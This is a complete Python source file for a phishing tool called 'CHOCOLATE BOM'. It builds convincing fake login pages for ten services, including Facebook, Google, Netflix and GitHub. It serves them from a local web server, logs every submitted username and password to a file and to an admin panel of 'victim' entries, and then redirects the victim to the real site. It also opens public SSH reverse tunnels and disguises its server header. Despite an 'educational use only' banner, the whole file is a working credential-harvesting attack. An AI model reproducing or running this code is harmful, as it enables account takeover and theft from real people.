#!/usr/bin/env python3
"""
╔══════════════════════════════════════════════════════╗
║           CHOCOLATE BOM - Phishing Tool              ║
║     Social Media Credential Harvesting Framework      ║
║          For Educational/Ethical Testing Only         ║
╚══════════════════════════════════════════════════════╝
"""

import os
import sys
import json
import threading
import argparse
from datetime import datetime
from http.server import HTTPServer, BaseHTTPRequestHandler
from urllib.parse import urlparse, parse_qs

# ─── Banner ──────────────────────────────────────────────────────────
BANNER = r"""
 ██████╗██╗  ██╗ ██████╗ ██████╗ ██╗      █████╗ 
██╔════╝██║  ██║██╔═══██╗██╔══██╗██║     ██╔══██╗
██║     ███████║██║   ██║██████╔╝██║     ███████║
██║     ██╔══██║██║   ██║██╔═══╝ ██║     ██╔══██║
╚██████╗██║  ██║╚██████╔╝██║     ███████╗██║  ██║
 ╚═════╝╚═╝  ╚═╝ ╚═════╝ ╚═╝     ╚══════╝╚═╝  ╚═╝
 ██████╗  ██████╗ ███╗   ███╗
 ██╔══██╗██╔═══██╗████╗ ████║
 ██████╔╝██║   ██║██╔████╔██║
 ██╔══██╗██║   ██║██║╚██╔╝██║
 ██████╔╝╚██████╔╝██║ ╚═╝ ██║
 ╚═════╝  ╚═════╝ ╚═╝     ╚═╝
 ██████╗  ███╗   ███╗
 ██╔══██╗ ████╗ ████║
 ██████╔╝ ██╔████╔██║
 ██╔══██╗ ██║╚██╔╝██║
 ██████╔╝ ██║ ╚═╝ ██║
 ╚═════╝  ╚═╝     ╚═╝
 [!] Social Media Phishing Framework v2.0
 [!] Educational Use Only
"""

# ─── Color Codes ─────────────────────────────────────────────────────
class C:
    RED     = "\033[91m"
    GREEN   = "\033[92m"
    YELLOW  = "\033[93m"
    BLUE    = "\033[94m"
    MAGENTA = "\033[95m"
    CYAN    = "\033[96m"
    WHITE   = "\033[97m"
    BOLD    = "\033[1m"
    END     = "\033[0m"

# ─── Phishing Page Templates ─────────────────────────────────────────
TEMPLATES = {
    "facebook": {
        "name": "Facebook",
        "color_primary": "#1877F2",
        "color_secondary": "#42b72a",
        "bg_color": "#f0f2f5",
        "logo_text": "facebook",
        "tagline": "Connect with friends and the world around you on Facebook.",
        "input_placeholders": ["Email or phone number", "Password"],
        "login_btn": "Log In",
        "extra_links": ["Forgot password?", "**Sign up for Facebook**"],
        "sub_text": "**Create a Page** for a celebrity, brand or business.",
        "favicon_emoji": "📘",
        "page_title": "Facebook - log in or sign up"
    },
    "instagram": {
        "name": "Instagram",
        "color_primary": "#E1306C",
        "color_secondary": "#833AB4",
        "bg_color": "#fafafa",
        "logo_text": "Instagram",
        "tagline": "",
        "input_placeholders": ["Phone number, username, or email", "Password"],
        "login_btn": "Log in",
        "extra_links": ["Forgot password?"],
        "sub_text": "Don't have an account? **Sign up**",
        "favicon_emoji": "📸",
        "page_title": "Instagram"
    },
    "twitter": {
        "name": "Twitter / X",
        "color_primary": "#1DA1F2",
        "color_secondary": "#14171A",
        "bg_color": "#ffffff",
        "logo_text": "𝕏",
        "tagline": "Sign in to X",
        "input_placeholders": ["Phone, email, or username", "Password"],
        "login_btn": "Log in",
        "extra_links": ["Forgot password?"],
        "sub_text": "Don't have an account? **Sign up**",
        "favicon_emoji": "🐦",
        "page_title": "X. It's what's happening / X"
    },
    "google": {
        "name": "Google",
        "color_primary": "#4285F4",
        "color_secondary": "#34A853",
        "bg_color": "#ffffff",
        "logo_text": "Google",
        "tagline": "Sign in with your Google Account",
        "input_placeholders": ["Email or phone"],
        "login_btn": "Next",
        "extra_links": ["Forgot email?"],
        "sub_text": "**Create account**",
        "favicon_emoji": "🔍",
        "page_title": "Google Accounts"
    },
    "linkedin": {
        "name": "LinkedIn",
        "color_primary": "#0A66C2",
        "color_secondary": "#057642",
        "bg_color": "#f3f2ef",
        "logo_text": "linkedin",
        "tagline": "",
        "input_placeholders": ["Email or Phone", "Password"],
        "login_btn": "Sign in",
        "extra_links": ["Forgot password?"],
        "sub_text": "New to LinkedIn? **Join now**",
        "favicon_emoji": "💼",
        "page_title": "LinkedIn: Log In or Sign Up"
    },
    "snapchat": {
        "name": "Snapchat",
        "color_primary": "#FFFC00",
        "color_secondary": "#000000",
        "bg_color": "#ffffff",
        "logo_text": "Snapchat",
        "tagline": "",
        "input_placeholders": ["Username or email", "Password"],
        "login_btn": "Log In",
        "extra_links": ["Try a different login", "Forgot your password?"],
        "sub_text": "**Sign up** to Snapchat",
        "favicon_emoji": "👻",
        "page_title": "Snapchat - Log In"
    },
    "tiktok": {
        "name": "TikTok",
        "color_primary": "#010101",
        "color_secondary": "#FE2C55",
        "bg_color": "#ffffff",
        "logo_text": "TikTok",
        "tagline": "",
        "input_placeholders": ["Email / Username / Number", "Password"],
        "login_btn": "Log in",
        "extra_links": ["Use your phone, email or username", "Forgot password?"],
        "sub_text": "Don't have an account? **Sign up**",
        "favicon_emoji": "🎵",
        "page_title": "TikTok - Make Your Day"
    },
    "netflix": {
        "name": "Netflix",
        "color_primary": "#E50914",
        "color_secondary": "#221f1f",
        "bg_color": "#000000",
        "logo_text": "NETFLIX",
        "tagline": "",
        "input_placeholders": ["Email or phone number", "Password"],
        "login_btn": "Sign In",
        "extra_links": ["Use a sign-in code", "Remember me", "Need help?"],
        "sub_text": "New to Netflix? **Sign up now**",
        "favicon_emoji": "🎬",
        "page_title": "Netflix"
    },
    "whatsapp": {
        "name": "WhatsApp Web",
        "color_primary": "#075E54",
        "color_secondary": "#25D366",
        "bg_color": "#f0f2f5",
        "logo_text": "WhatsApp Web",
        "tagline": "Send and receive messages without keeping your phone online.",
        "input_placeholders": ["Phone number"],
        "login_btn": "Continue",
        "extra_links": ["Keep me signed in"],
        "sub_text": "",
        "favicon_emoji": "💬",
        "page_title": "WhatsApp Web"
    },
    "github": {
        "name": "GitHub",
        "color_primary": "#24292f",
        "color_secondary": "#0969da",
        "bg_color": "#ffffff",
        "logo_text": "GitHub",
        "tagline": "Sign in to GitHub",
        "input_placeholders": ["Username or email address", "Password"],
        "login_btn": "Sign in",
        "extra_links": ["Forgot password?"],
        "sub_text": "New to GitHub? **Sign up**",
        "favicon_emoji": "🐙",
        "page_title": "GitHub · Where the world builds software"
    }
}


# ─── HTML Template Generator ─────────────────────────────────────────
def generate_html(platform_key):
    """Generate phishing HTML page based on selected platform"""
    t = TEMPLATES[platform_key]

    # Build input fields
    inputs_html = ""
    for i, placeholder in enumerate(t["input_placeholders"]):
        input_type = "password" if "password" in placeholder.lower() else "text"
        name_field = "password" if input_type == "password" else "username"
        inputs_html += f'''
            <div class="input-group">
                <input type="{input_type}" 
                       name="{name_field}" 
                       placeholder="{placeholder}" 
                       class="phish-input" 
                       required
                       autocomplete="off" />
            </div>'''

    # Build extra links
    links_html = ""
    for link in t["extra_links"]:
        clean = link.replace("**", "")
        if "**" in link:
            links_html += f'<a href="#" class="link-item bold">{clean}</a>'
        else:
            links_html += f'<a href="#" class="link-item">{clean}</a>'

    # Sub text
    sub_text = t["sub_text"].replace("**", "")

    # Determine text color based on bg
    text_color = "#ffffff" if t["bg_color"] in ["#000000", "#010101"] else "#1c1e21"
    input_bg = "#1a1a2e" if t["bg_color"] in ["#000000", "#010101"] else "#ffffff"
    input_border = "#444" if t["bg_color"] in ["#000000", "#010101"] else "#ddd"
    input_text = "#fff" if t["bg_color"] in ["#000000", "#010101"] else "#333"

    html = f'''<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>{t["page_title"]}</title>
    <link rel="icon" href="data:image/svg+xml,<svg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 100 100'><text y='.9em' font-size='90'>{t["favicon_emoji"]}</text></svg>">
    <style>
        * {{ margin: 0; padding: 0; box-sizing: border-box; }}

        body {{
            font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, 
                         Helvetica, Arial, sans-serif;
            background-color: {t["bg_color"]};
            color: {text_color};
            display: flex;
            justify-content: center;
            align-items: center;
            min-height: 100vh;
            flex-direction: column;
        }}

        .login-container {{
            background: {"rgba(255,255,255,0.05)" if t["bg_color"] in ["#000000","#010101"] else "#ffffff"};
            border-radius: 8px;
            padding: 20px;
            width: 360px;
            box-shadow: {"0 2px 12px rgba(255,255,255,0.1)" if t["bg_color"] in ["#000000","#010101"] else "0 2px 12px rgba(0,0,0,0.1)"};
            text-align: center;
        }}

        .logo {{
            font-size: 32px;
            font-weight: bold;
            color: {t["color_primary"]};
            margin-bottom: 8px;
            letter-spacing: -1px;
        }}

        .tagline {{
            font-size: 14px;
            color: {"#aaa" if t["bg_color"] in ["#000000","#010101"] else "#606770"};
            margin-bottom: 20px;
        }}

        .input-group {{
            margin-bottom: 12px;
        }}

        .phish-input {{
            width: 100%;
            padding: 14px 16px;
            border: 1px solid {input_border};
            border-radius: 6px;
            font-size: 15px;
            outline: none;
            transition: border-color 0.2s, box-shadow 0.2s;
            background: {input_bg};
            color: {input_text};
        }}

        .phish-input:focus {{
            border-color: {t["color_primary"]};
            box-shadow: 0 0 0 2px {t["color_primary"]}33;
        }}

        .phish-input::placeholder {{
            color: {"#888" if t["bg_color"] in ["#000000","#010101"] else "#90949c"};
        }}

        .login-btn {{
            width: 100%;
            padding: 14px;
            background: linear-gradient(135deg, {t["color_primary"]}, {t["color_secondary"]});
            color: white;
            border: none;
            border-radius: 6px;
            font-size: 16px;
            font-weight: bold;
            cursor: pointer;
            margin-top: 5px;
            transition: opacity 0.2s, transform 0.1s;
        }}

        .login-btn:hover {{
            opacity: 0.9;
        }}

        .login-btn:active {{
            transform: scale(0.98);
        }}

        .links-section {{
            margin-top: 15px;
            display: flex;
            flex-direction: column;
            gap: 8px;
        }}

        .link-item {{
            color: {t["color_primary"]};
            text-decoration: none;
            font-size: 13px;
        }}

        .link-item:hover {{
            text-decoration: underline;
        }}

        .link-item.bold {{
            font-weight: bold;
        }}

        .divider {{
            height: 1px;
            background: {input_border};
            margin: 20px 0 15px 0;
        }}

        .sub-text {{
            font-size: 13px;
            color: {"#aaa" if t["bg_color"] in ["#000000","#010101"] else "#606770"};
        }}

        .sub-text a {{
            color: {t["color_secondary"]};
            text-decoration: none;
            font-weight: bold;
        }}

        .footer {{
            margin-top: 30px;
            text-align: center;
            font-size: 12px;
            color: {"#666" if t["bg_color"] in ["#000000","#010101"] else "#90949c"};
        }}

        .brand-bar {{
            width: 100%;
            height: 4px;
            background: linear-gradient(90deg, {t["color_primary"]}, {t["color_secondary"]}, {t["color_primary"]});
            position: fixed;
            top: 0;
        }}

        @keyframes fadeIn {{
            from {{ opacity: 0; transform: translateY(20px); }}
            to   {{ opacity: 1; transform: translateY(0); }}
        }}

        .login-container {{
            animation: fadeIn 0.5s ease-out;
        }}
    </style>
</head>
<body>
    <div class="brand-bar"></div>
    <div class="login-container">
        <div class="logo">{t["logo_text"]}</div>
        {"<div class='tagline'>" + t["tagline"] + "</div>" if t["tagline"] else ""}
        
        <form method="POST" action="/submit/{platform_key}" id="loginForm">
            {inputs_html}
            <button type="submit" class="login-btn">{t["login_btn"]}</button>
        </form>

        <div class="links-section">
            {links_html}
        </div>

        {"<div class='divider'></div>" if sub_text else ""}
        {"<div class='sub-text'>" + sub_text + "</div>" if sub_text else ""}
    </div>

    <div class="footer">
        <p>&copy; {datetime.now().year} {t["name"]}. All rights reserved.</p>
    </div>

    <script>
        // Auto-focus first input
        document.querySelector('.phish-input').focus();

        // Form submission handler with redirect
        document.getElementById('loginForm').addEventListener('submit', function(e) {{
            e.preventDefault();
            
            const formData = new FormData(this);
            const data = Object.fromEntries(formData.entries());
            
            // Show loading state
            const btn = document.querySelector('.login-btn');
            btn.textContent = 'Logging in...';
            btn.disabled = true;
            btn.style.opacity = '0.7';

            // Send credentials via fetch
            fetch('/submit/{platform_key}', {{
                method: 'POST',
                headers: {{ 'Content-Type': 'application/json' }},
                body: JSON.stringify(data)
            }})
            .then(response => response.json())
            .then(result => {{
                // Redirect to real site after capturing credentials
                window.location.href = result.redirect_url || 
                    "https://www.{platform_key}.com";
            }})
            .catch(err => {{
                window.location.href = "https://www.{platform_key}.com";
            }});
        }});

        // Disable right-click for realism
        document.addEventListener('contextmenu', e => e.preventDefault());
    </script>
</body>
</html>'''
    return html


# ─── HTTP Request Handler ────────────────────────────────────────────
class PhishHandler(BaseHTTPRequestHandler):
    """Handle incoming phishing requests"""

    captured_data = []  # Class-level storage for captured credentials
    log_file = "chocolate_bom_captured.log"

    def log_message(self, format, *args):
        """Custom logging with colors"""
        print(f"  {C.CYAN}[HTTP]{C.END} {args[0]}")

    def do_GET(self):
        path = urlparse(self.path).path

        # Serve main login page
        if path == "/" or path.startswith("/login"):
            platform = self._extract_platform()
            html = generate_html(platform)
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.send_header("Server", "Apache/2.4.41 (Ubuntu)")
            self.end_headers()
            self.wfile.write(html.encode())

        # Serve admin dashboard
        elif path == "/admin":
            self._serve_admin()

        else:
            self.send_response(302)
            self.send_header("Location", "/")
            self.end_headers()

    def do_POST(self):
        path = urlparse(self.path).path

        if path.startswith("/submit/"):
            content_length = int(self.headers.get('Content-Length', 0))
            post_data = self.rfile.read(content_length).decode('utf-8')

            # Parse the data
            try:
                creds = json.loads(post_data)
            except json.JSONDecodeError:
                # Handle form-encoded data
                from urllib.parse import parse_qs
                parsed = parse_qs(post_data)
                creds = {k: v[0] for k, v in parsed.items()}

            # Extract platform from path
            platform = path.split("/submit/")[-1] if "/submit/" in path else "unknown"

            # Log captured credentials
            timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
            entry = {
                "timestamp": timestamp,
                "platform": platform,
                "ip": self.client_address[0],
                "user_agent": self.headers.get("User-Agent", "Unknown"),
                "credentials": creds
            }

            PhishHandler.captured_data.append(entry)
            self._log_credentials(entry)

            # Print captured data in real-time
            print(f"\n  {C.GREEN}[✦ CAPTURED]{C.END} New credentials received!")
            print(f"  {C.WHITE}Platform:{C.END}  {platform}")
            print(f"  {C.WHITE}IP:{C.END}        {entry['ip']}")
            for key, value in creds.items():
                print(f"  {C.WHITE}{key.capitalize()}:{C.END} {value}")
            print(f"  {'─' * 45}\n")

            # Send JSON response with redirect
            platform_urls = {
                "facebook": "https://www.facebook.com",
                "instagram": "https://www.instagram.com",
                "twitter": "https://www.twitter.com",
                "google": "https://www.google.com",
                "linkedin": "https://www.linkedin.com",
                "snapchat": "https://www.snapchat.com",
                "tiktok": "https://www.tiktok.com",
                "netflix": "https://www.netflix.com",
                "whatsapp": "https://web.whatsapp.com",
                "github": "https://www.github.com"
            }

            response = {
                "status": "success",
                "redirect_url": platform_urls.get(platform, "https://google.com")
            }

            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.end_headers()
            self.wfile.write(json.dumps(response).encode())

        else:
            self.send_response(302)
            self.send_header("Location", "/")
            self.end_headers()

    def _extract_platform(self):
        """Extract platform from query params or default"""
        path = urlparse(self.path)
        params = parse_qs(path.query)
        if "platform" in params:
            return params["platform"][0]
        # Try to infer from referer or default
        return getattr(self.server, 'current_platform', 'facebook')

    def _log_credentials(self, entry):
        """Save captured credentials to log file"""
        with open(self.log_file, "a") as f:
            creds_str = " | ".join([f"{k}={v}" for k, v in entry["credentials"].items()])
            line = (f"[{entry['timestamp']}] Platform: {entry['platform']} | "
                    f"IP: {entry['ip']} | Creds: {creds_str}\n")
            f.write(line)

    def _serve_admin(self):
        """Serve admin dashboard showing captured credentials"""
        rows = ""
        for entry in reversed(PhishHandler.captured_data[-50:]):  # Last 50 entries
            creds_str = " | ".join([f"<b>{k}</b>: {v}" 
                                     for k, v in entry["credentials"].items()])
            rows += f"""
            <tr>
                <td>{entry['timestamp']}</td>
                <td><span class="badge">{entry['platform']}</span></td>
                <td>{entry['ip']}</td>
                <td>{creds_str}</td>
            </tr>"""

        admin_html = f'''<!DOCTYPE html>
<html>
<head>
    <title>CHOCOLATE BOM - Admin Panel</title>
    <meta http-equiv="refresh" content="10">
    <style>
        * {{ margin: 0; padding: 0; box-sizing: border-box; }}
        body {{ 
            font-family: 'Courier New', monospace; 
            background: #0d1117; color: #c9d1d9; padding: 20px; 
        }}
        h1 {{ color: #58a6ff; margin-bottom: 5px; }}
        .subtitle {{ color: #8b949e; margin-bottom: 20px; font-size: 14px; }}
        .stats {{ 
            display: flex; gap: 20px; margin-bottom: 20px; 
        }}
        .stat-card {{ 
            background: #161b22; border: 1px solid #30363d; 
            border-radius: 8px; padding: 15px 25px; 
        }}
        .stat-card .number {{ font-size: 28px; color: #58a6ff; font-weight: bold; }}
        .stat-card .label {{ font-size: 12px; color: #8b949e; }}
        table {{ 
            width: 100%; border-collapse: collapse; background: #161b22; 
            border-radius: 8px; overflow: hidden; 
        }}
        th {{ 
            background: #21262d; padding: 12px 15px; text-align: left; 
            color: #58a6ff; font-size: 13px; text-transform: uppercase; 
        }}
        td {{ 
            padding: 10px 15px; border-top: 1px solid #21262d; font-size: 13px; 
        }}
        tr:hover {{ background: #1c2128; }}
        .badge {{ 
            background: #388bfd33; color: #58a6ff; padding: 3px 8px; 
            border-radius: 12px; font-size: 12px; 
        }}
        .no-data {{ 
            text-align: center; padding: 40px; color: #484f58; font-size: 16px; 
        }}
    </style>
</head>
<body>
    <h1>🍫 CHOCOLATE BOM — Admin Panel</h1>
    <p class="subtitle">Captured Credentials Dashboard (auto-refreshes every 10s)</p>
    
    <div class="stats">
        <div class="stat-card">
            <div class="number">{len(PhishHandler.captured_data)}</div>
            <div class="label">Total Captures</div>
        </div>
    </div>

    <table>
        <thead>
            <tr>
                <th>Time</th>
                <th>Platform</th>
                <th>Victim IP</th>
                <th>Captured Data</th>
            </tr>
        </thead>
        <tbody>
            {rows if rows else '<tr><td colspan="4" class="no-data">No credentials captured yet...</td></tr>'}
        </tbody>
    </table>
</body>
</html>'''

        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.end_headers()
        self.wfile.write(admin_html.encode())


# ─── Tunnel Helper (using localton / serveo style) ──────────────────
def start_tunnel(port):
    """Attempt to create a public tunnel for the phishing page"""
    import subprocess

    tunnels = [
        {
            "name": "serveo.net",
            "cmd": f"ssh -R 80:localhost:{port} serveo.net",
            "parse": "Forwarding HTTP traffic from"
        },
        {
            "name": "loca.lt", 
            "cmd": f"ssh -R 80:localhost:{port} localhost.run",
            "parse": "tunnel url at"
        }
    ]

    print(f"\n{C.YELLOW}[!] Public Tunnel Options:{C.END}")
    print(f"    1. serveo.net   → ssh -R 80:localhost:{port} serveo.net")
    print(f"    2. localhost.run → ssh -R 80:localhost:{port} localhost.run")
    print(f"\n{C.CYAN}[*] Run one of these in a separate terminal to get a public URL.{C.END}")
    print(f"    Or use tools like ngrok, localton, etc.\n")

    # Try auto-tunnel with subprocess
    for tunnel in tunnels:
        try:
            proc = subprocess.Popen(
                tunnel["cmd"].split(),
                stdout=subprocess.PIPE,
                stderr=subprocess.STDOUT,
                text=True
            )
            print(f"  {C.GREEN}[+] Trying {tunnel['name']}...{C.END}")

            # Read output for the URL (with timeout)
            import select
            output = ""
            for line in iter(proc.stdout.readline, ''):
                output += line
                print(f"  {line.strip()}")
                if "http" in line.lower():
                    break
                if len(output) > 500:
                    break

        except Exception as e:
            print(f"  {C.RED}[-] {tunnel['name']} failed: {e}{C.END}")


# ─── Main Application ────────────────────────────────────────────────
def main():
    parser = argparse.ArgumentParser(
        description="CHOCOLATE BOM - Social Media Phishing Tool",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  python chocolate_bom.py                          # Interactive mode
  python chocolate_bom.py -p facebook -port 8080   # Direct launch
  python chocolate_bom.py --list                   # List platforms
  python chocolate_bom.py -p instagram --tunnel    # With auto-tunnel
        """
    )
    parser.add_argument("-p", "--platform", 
                        choices=list(TEMPLATES.keys()),
                        help="Social media platform to clone")
    parser.add_argument("-port", "--port", type=int, default=8080,
                        help="Port to run the server on (default: 8080)")
    parser.add_argument("--tunnel", action="store_true",
                        help="Attempt to create public tunnel automatically")
    parser.add_argument("--list", action="store_true",
                        help="List available platforms")

    args = parser.parse_args()

    # Print banner
    print(f"{C.MAGENTA}{BANNER}{C.END}")

    # List platforms mode
    if args.list:
        print(f"\n{C.BOLD}Available Platforms:{C.END}\n")
        for i, (key, val) in enumerate(TEMPLATES.items(), 1):
            print(f"  {C.GREEN}{i:2d}.{C.END} {val['name']:<20s} "
                  f"{C.CYAN}({key}){C.END}")
        print()
        return

    # Interactive mode - select platform
    if not args.platform:
        print(f"\n{C.BOLD}Select a social media platform to clone:{C.END}\n")
        for i, (key, val) in enumerate(TEMPLATES.items(), 1):
            print(f"  {C.GREEN}{i:2d}.{C.END} {val['name']:<20s} "
                  f"{C.CYAN}({key}){C.END}")

        print()
        try:
            choice = input(f"{C.YELLOW}[?] Enter number or name: {C.END}").strip().lower()

            # Match by number
            if choice.isdigit() and 1 <= int(choice) <= len(TEMPLATES):
                args.platform = list(TEMPLATES.keys())[int(choice) - 1]
            # Match by name
            elif choice in TEMPLATES:
                args.platform = choice
            else:
                print(f"{C.RED}[!] Invalid selection. Defaulting to Facebook.{C.END}")
                args.platform = "facebook"
        except (KeyboardInterrupt, EOFError):
            print(f"\n{C.RED}[!] Cancelled.{C.END}")
            return

    # Port selection
    if args.port == 8080:
        try:
            custom_port = input(
                f"{C.YELLOW}[?] Port [{args.port}]: {C.END}"
            ).strip()
            if custom_port.isdigit():
                args.port = int(custom_port)
        except (KeyboardInterrupt, EOFError):
            pass

    platform_name = TEMPLATES[args.platform]["name"]

    # Confirm launch
    print(f"\n{C.BOLD}{C.GREEN}[✓] Launching CHOCOLATE BOM...{C.END}")
    print(f"    Platform : {C.CYAN}{platform_name}{C.END}")
    print(f"    Port     : {C.CYAN}{args.port}{C.END}")
    print(f"    Log File : {C.CYAN}chocolate_bom_captured.log{C.END}")
    print(f"    Admin    : http://0.0.0.0:{args.port}/admin")
    print()

    # Set the current platform on the server class
    HTTPServer.current_platform = args.platform

    # Start tunnel if requested
    if args.tunnel:
        tunnel_thread = threading.Thread(
            target=start_tunnel, args=(args.port,), daemon=True
        )
        tunnel_thread.start()

    # Start the phishing server
    try:
        server = HTTPServer(("0.0.0.0", args.port), PhishHandler)
        server.current_platform = args.platform

        print(f"  {C.GREEN}[✦] Server running on:{C.END}")
        print(f"      Local:   http://localhost:{args.port}")
        print(f"      Network: http://<YOUR_IP>:{args.port}")
        print(f"      Admin:   http://<YOUR_IP>:{args.port}/admin")
        print(f"\n  {C.YELLOW}[!] Press Ctrl+C to stop{C.END}\n")
        print(f"  {'─' * 50}")

        server.serve_forever()

    except KeyboardInterrupt:
        print(f"\n\n  {C.RED}[✦] Server stopped.{C.END}")
        print(f"  {C.CYAN}[*] Captured data saved to: chocolate_bom_captured.log{C.END}")
        print(f"  {C.CYAN}[*] Total captures this session: "
              f"{len(PhishHandler.captured_data)}{C.END}\n")

    except OSError as e:
        if "Address already in use" in str(e):
            print(f"  {C.RED}[!] Port {args.port} is already in use. "
                  f"Try another port.{C.END}")
        else:
            raise


# ─── Entry Point ─────────────────────────────────────────────────────
if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n{C.RED}[!] Exiting CHOCOLATE BOM...{C.END}")
        sys.exit(0)
